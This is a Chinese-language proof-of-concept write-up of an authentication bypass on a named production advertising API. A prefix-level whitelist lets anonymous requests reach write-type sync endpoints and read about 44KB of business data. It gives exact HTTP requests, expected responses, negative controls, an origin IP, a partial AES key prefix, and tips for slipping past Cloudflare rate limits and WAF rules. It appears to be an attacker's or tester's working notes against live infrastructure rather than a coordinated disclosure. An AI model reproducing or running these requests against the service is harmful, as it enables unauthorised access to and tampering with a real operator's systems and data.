# 生产域 apidocument.adcs02.top 根级 /advertise/sync/** 前缀白名单整体绕过 token 门（明文响应）

## 一句话结论
生产域 apidocument.adcs02.top（Cloudflare 前置，ad-advertise-server 独立根级路由）把整个 `/advertise/sync/**` 前缀列入免鉴权白名单，粒度是「前缀」而非逐端点：任意 `/advertise/sync/<随机串>` 都越过 token 门落到服务层 404（`{"code":1,"msg":"资源不存在"}`）；写语义同步端点匿名直接进业务逻辑（`code:-1` 业务错误）；读端点匿名取回 44KB 业务密文（`code:0`）。**响应为明文 JSON（无 AES-256-GCM 加密信封）**，与源站/测试域不同，前置无需 AES 密钥。

## 前置条件
1. 可访问生产域 `apidocument.adcs02.top`（Cloudflare 前置）。
2. 无需任何 token / Cookie / Authorization 头。
3. （可选）接口文档匿名可读：`GET /advertise/v3/api-docs`（200/10262B）。
4. 响应为明文 JSON，无需 AES-256-GCM 密钥解密外层信封（源站 18.138.108.53 与测试域 test-apidocument.devadcs01.top 的同族路由是 AES 信封，本生产域不是）。

## 原理
`ad-advertise-server` 的路由鉴权不是统一中间件，而是逐路由配置。生产域根级 `/advertise/sync/**` 被整体放入免鉴权白名单（按前缀匹配，非逐端点），因此：
- 任意 `/advertise/sync/<随机串>` → 越过 token 门，落到服务层 404（`{"code":1,"msg":"资源不存在"}`），而非 `{"code":10,"msg":"非法token"}`。
- 同 host 的 `/advertise/config/**`、`/advertise/sdk/ad/request`、`/advertise/telegram/webhook/receive`、`/api/admin-api/system/**` 仍稳定返回 31B `{"code":10,"msg":"非法token"}` —— 证明差异来自路由级白名单而非身份判别。

## 复现步骤

### 1) 写语义同步端点匿名进入业务逻辑（核心命中）
```http
POST /advertise/sync/syncAdData HTTP/1.1
Host: apidocument.adcs02.top
Content-Type: application/json

[]
```
预期：HTTP 200 / 74B `{"code":-1,"msg":"接口已过期，请在后台添加广告","data":null}`。
判据：进入业务处理（若被 token 门控，应为 31B `{"code":10,"msg":"非法token"}`）。

```http
POST /advertise/sync/syncAdDataForFile HTTP/1.1
Host: apidocument.adcs02.top
Content-Type: application/json

{}
```
预期：HTTP 200，body 为 code:-1 业务错误（进入业务逻辑）。

### 2) 前缀整体放行验证（随机子路径也越过 token 门）
```http
GET /advertise/sync/zzrandom9f8e7d HTTP/1.1
Host: apidocument.adcs02.top
```
预期：HTTP 404 / 46B `{"code":1,"msg":"资源不存在","data":null}` —— 服务层 404，非 token 门（若被门控应为 code:10）。

### 3) 匿名读取业务数据（佐证实际影响）
```http
POST /advertise/sync/getAdvertiseSupermarketList HTTP/1.1
Host: apidocument.adcs02.top
Content-Type: text/plain

{}
```
预期：HTTP 200 / 44344B `{"code":0,"msg":"操作成功","data":"vKSbA4VY...（base64 业务密文，约 44315 字符）"}`。

### 4) 阴性对照（证明是白名单差异而非全局免鉴权）
```http
GET /advertise/telegram/webhook/receive HTTP/1.1
Host: apidocument.adcs02.top
```
预期：HTTP 200 / 31B `{"code":10,"msg":"非法token"}`。

```http
GET /advertise/sdk/ad/request HTTP/1.1
Host: apidocument.adcs02.top
```
预期：HTTP 200 / 31B `{"code":10,"msg":"非法token"}`。

```http
GET /api/admin-api/system/config/getConfigByKeys?configKeys=spring.datasource.url HTTP/1.1
Host: apidocument.adcs02.top
```
预期：HTTP 200 / 31B `{"code":10,"msg":"非法token"}`（与随机路径 `/api/admin-api/system/<rand>/probe` 响应逐字节同构）。

## 判据汇总
- 命中：`/advertise/sync/**` 任意端点无 token → 200/404 且 body 为 `code:0` / `code:-1` / `code:1`（业务层/服务层），而非 `code:10 非法token`。
- 门控对照：同 host `/advertise/sdk/ad/request`、`/advertise/telegram/webhook/receive`、`/advertise/config/**`、`/api/admin-api/system/**` → 31B `code:10 非法token`。
- 明文响应：外层 JSON 明文（无 AES 信封），`getAdvertiseSupermarketList` 的 data 字段为 base64 业务密文。

## 失败常见原因
1. 打错 host：本条目针对生产域 `apidocument.adcs02.top`（根级 `/advertise/sync/**`，无 `/api/` 前缀）。源站 18.138.108.53 是 `/api/advertise/sync/**`（AES 信封），测试域 test-apidocument.devadcs01.top 根级 `/advertise/**` 也是 AES 信封 —— 三者响应格式不同。
2. 误以为需要 AES 密钥：本生产域响应为明文 JSON，无需解密外层信封；只有源站/测试域才需要 d406af… 密钥。
3. 忘带 Content-Type：POST 写语义端点用 `application/json`，读端点 getAdvertiseSupermarketList 用 `text/plain`（body `{}`）。
4. 走了 CDN 缓存或 WAF：保持正常 UA、控速，避免触发 Cloudflare 拦截。
5. 若随机串返回 code:10 而非 code:1，说明该前缀已被收紧或已加鉴权，需重新枚举当前白名单范围。

## 影响
- 本次验证未投递真实数据（空数组/空体，无写入、无副作用）。
- 影响上限：非预期调用同步族接口 + 匿名业务数据读取。
- 写端点（syncAdData / syncAdDataForFile）一旦补齐合法 merchant/app/广告位参数即可被匿名调用（写语义匿名进入业务逻辑）。